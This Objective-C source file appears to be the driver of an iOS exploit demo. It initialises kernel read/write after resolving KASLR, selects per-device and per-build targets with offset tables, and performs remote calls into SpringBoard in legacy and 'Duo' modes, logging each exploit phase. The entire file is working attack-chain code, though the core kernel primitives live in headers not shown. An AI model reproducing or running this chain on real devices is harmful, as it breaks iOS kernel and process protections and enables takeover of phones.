#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_remote.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
    } @catch (__unused NSException *exception) {
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static NSData *DefaultIconData(void)
{
    NSString *path = [NSBundle.mainBundle
        pathForResource:@"revealer_squircle" ofType:@"png"];
    return path ? [NSData dataWithContentsOfFile:path] : nil;
}

static BOOL RunDuoMode(BOOL stop, NSData *iconData,
                       void (^report)(NSInteger stage),
                       NSString **errorOut)
{
    if (!iconData && !stop) iconData = DefaultIconData();
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = NO;
    if (attached) {
        krw_log_block_t logger = ^(NSString *line) {
            DemoLog(line);
        };
        if (stop) {
            passed = krw_duo_remote_stop(report, logger, &error);
        } else {
            passed = krw_duo_remote_call_with_icon(iconData, report, logger,
                                                   &error);
        }
    }

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        NSString *message = [NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"];
        DemoLog(message);
        if (errorOut) *errorOut = message;
    }
    return passed;
}

static BOOL RunLegacyMode(BOOL stop, NSData *iconData, KRWInfo info,
                          void (^report)(NSInteger stage),
                          NSString **errorOut)
{
    if (!iconData && !stop) iconData = DefaultIconData();
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionAdmit(&error)) {
        DemoLog(error);
        if (errorOut) *errorOut = error;
        return NO;
    }
    if (!RCBulkSessionBegin(&error)) {
        NSString *message = [NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error];
        DemoLog(message);
        if (errorOut) *errorOut = message;
        return NO;
    }

    int status = stop ? rc_stop(report) : rc_run_with_icon(iconData, report);

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        NSString *message = [NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError];
        DemoLog(message);
        if (errorOut) *errorOut = message;
        return NO;
    }
    if (status != 0) {
        NSString *message = [NSString stringWithFormat:
            @"RemoteCall %@ failed: %d", stop ? @"stop" : @"run", status];
        DemoLog(message);
        if (errorOut) *errorOut = message;
        return NO;
    }
    return YES;
}

BOOL DemoRemoteCallUsingExistingSession(NSData *iconData,
                                        void (^progress)(NSInteger stage),
                                        NSString **errorMessage)
{
    if (!krw_is_ready()) {
        if (errorMessage) *errorMessage = @"KRW session is not active";
        return NO;
    }
    NSString *machine = nil, *build = nil;
    RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
    if (target == RCDemoTargetUnsupported ||
        target == RCDemoTargetGenericGenerated) {
        NSString *message = [NSString stringWithFormat:
            @"SpringBoard RemoteCall is not supported on %@/%@",
            machine ?: @"?", build ?: @"?"];
        DemoLog(message);
        if (errorMessage) *errorMessage = message;
        return NO;
    }
    KRWInfo info = krw_info();
    BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
        target == RCDemoTargetX1Phone24A446;
    if (x1RemoteCall) {
        return RunDuoMode(NO, iconData, progress, errorMessage);
    }
    return RunLegacyMode(NO, iconData, info, progress, errorMessage);
}

BOOL DemoRemoteStopUsingExistingSession(void (^progress)(NSInteger stage),
                                        NSString **errorMessage)
{
    if (!krw_is_ready()) {
        if (errorMessage) *errorMessage = @"KRW session is not active";
        return NO;
    }
    NSString *machine = nil, *build = nil;
    RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
    if (target == RCDemoTargetUnsupported ||
        target == RCDemoTargetGenericGenerated) {
        NSString *message = [NSString stringWithFormat:
            @"SpringBoard RemoteCall is not supported on %@/%@",
            machine ?: @"?", build ?: @"?"];
        DemoLog(message);
        if (errorMessage) *errorMessage = message;
        return NO;
    }
    KRWInfo info = krw_info();
    BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
        target == RCDemoTargetX1Phone24A446;
    if (x1RemoteCall) {
        return RunDuoMode(YES, nil, progress, errorMessage);
    }
    return RunLegacyMode(YES, nil, info, progress, errorMessage);
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    return RunDuoMode(NO, nil, ^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    }, NULL);
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    return RunLegacyMode(NO, nil, info, ^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    }, NULL);
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            report(DemoPhaseFailed);
            return;
        }

        if (target == RCDemoTargetLegacy24B156) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        if (target == RCDemoTargetGenericGenerated) {
            // Generic device/build: offsets come from the precomputed table.
            // Verify kernel R/W with the public KRW probe instead of an
            // unvalidated RemoteCall layout.
            int probe = krw_run_probe();
            if (probe != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:
                    @"KRW probe failed for %@/%@: %@",
                    machine, build, krw_last_error()]);
                report(DemoPhaseFailed);
                return;
            }
            DemoLog([NSString stringWithFormat:
                @"KRW probe passed for %@/%@", machine, build]);
            report(DemoPhaseDone);
            return;
        }

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
